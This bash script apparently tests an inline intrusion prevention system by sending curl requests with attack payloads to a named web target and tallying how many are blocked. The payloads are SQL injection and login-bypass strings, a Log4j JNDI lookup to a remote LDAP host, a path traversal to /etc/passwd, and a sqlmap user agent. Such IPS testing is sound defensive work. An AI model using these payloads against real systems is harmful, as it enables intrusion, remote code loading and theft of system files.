#!/bin/bash
# run_attacks.sh: Automated in-line exploit injection test
set -uo pipefail

TARGET_URL="http://kebo.pens.ac.id"
TOTAL_ATTACKS=0
BLOCKED_ATTACKS=0

execute_exploit() {
    local name="$1"
    local cmd="$2"
    TOTAL_ATTACKS=$((TOTAL_ATTACKS + 1))
    echo -n "[*] Testing: ${name} ... "
    
    # Run curl on edge-client
    set +e
    output=$(ssh edge-client "${cmd} -v" 2>&1)
    exit_code=$?
    set -e
    
    if [ $exit_code -eq 28 ] || echo "${output}" | grep -qE "timed out|Connection reset|Failed|0 bytes received|Operation timed out"; then
        echo ">> BLOCKED (In-Line Drop, Exit: ${exit_code}) <<"
        BLOCKED_ATTACKS=$((BLOCKED_ATTACKS + 1))
    else
        echo "!! PASSED (Allowed, Exit: ${exit_code}) !!"
    fi
}

echo "=========================================================="
echo " Running Automated Edge IPS Exploit Injection Suite"
echo " Sending traffic from edge-client -> edge-node (10.0.0.1)"
echo "=========================================================="

execute_exploit "SQLi: UNION SELECT" \
  "curl --connect-timeout 2 -m 3 -s '${TARGET_URL}/?id=1%20UNION%20SELECT%201,version()'"

execute_exploit "SQLi: OR 1=1 Auth Bypass" \
  "curl --connect-timeout 2 -m 3 -s '${TARGET_URL}/login?user=admin%27%20OR%201=1--'"

execute_exploit "Log4j: JNDI LDAP Injection" \
  "curl --connect-timeout 2 -m 3 -s -H 'User-Agent: \${jndi:ldap://192.168.1.1/exploit}' '${TARGET_URL}/'"

execute_exploit "Path Traversal: /etc/passwd" \
  "curl --connect-timeout 2 -m 3 -s '${TARGET_URL}/static/../../../../etc/passwd'"

execute_exploit "Malicious User-Agent: sqlmap" \
  "curl --connect-timeout 2 -m 3 -s -A 'sqlmap/1.6#stable' '${TARGET_URL}/'"

echo ""
echo "=========================================================="
echo " Results: ${BLOCKED_ATTACKS} / ${TOTAL_ATTACKS} Attacks Blocked"
echo " Block Rate: $(awk "BEGIN {printf \"%.1f\", (${BLOCKED_ATTACKS}/${TOTAL_ATTACKS})*100}")%"
echo " Check live dashboard at: http://${CONTROLLER_IP:-10.91.128.38}:5601"
echo "=========================================================="
